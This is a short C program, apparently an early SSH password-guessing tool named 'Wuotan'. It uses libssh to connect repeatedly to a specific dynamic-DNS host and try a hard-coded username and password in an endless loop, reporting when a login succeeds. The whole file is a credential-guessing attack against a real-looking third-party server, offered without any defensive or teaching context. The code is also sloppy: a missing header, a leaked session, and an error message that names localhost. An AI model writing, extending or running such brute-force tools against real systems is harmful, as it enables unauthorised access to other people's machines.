#include <stdio.h>
#include <stdlib.h>
#include <libssh/libssh.h>

int try_password(char *username, char *password) {
    fprintf(stdout, "Trying user: %s, password: %s\n", username, password);
    ssh_session my_ssh_session = ssh_new();
    int rc;

    if (my_ssh_session == NULL) {
        return 0;
    }
    ssh_options_set(my_ssh_session, SSH_OPTIONS_HOST, "elizast.ddns.net");
 
    rc = ssh_connect(my_ssh_session);
    if (rc != SSH_OK) {
        fprintf(stderr, "Error connecting to localhost: %s\n", ssh_get_error(my_ssh_session));
        sleep(30);
        return 0;
    }

    rc = ssh_userauth_password(my_ssh_session, username, password);
    if (rc != SSH_AUTH_SUCCESS) {
        fprintf(stderr, "Error authenticating with password: %s\n", ssh_get_error(my_ssh_session));
        ssh_disconnect(my_ssh_session);
        ssh_free(my_ssh_session);
        return 0;
    }
    else {
        fprintf(stdout, "Login worked!\n");
        ssh_disconnect(my_ssh_session);
        ssh_free(my_ssh_session);
        return 1;
    }

    
}

int crack() {
    printf("Starting Wuotan...\n");
    while (1) {
        try_password("sten", "sten");
    }
    return 1;
}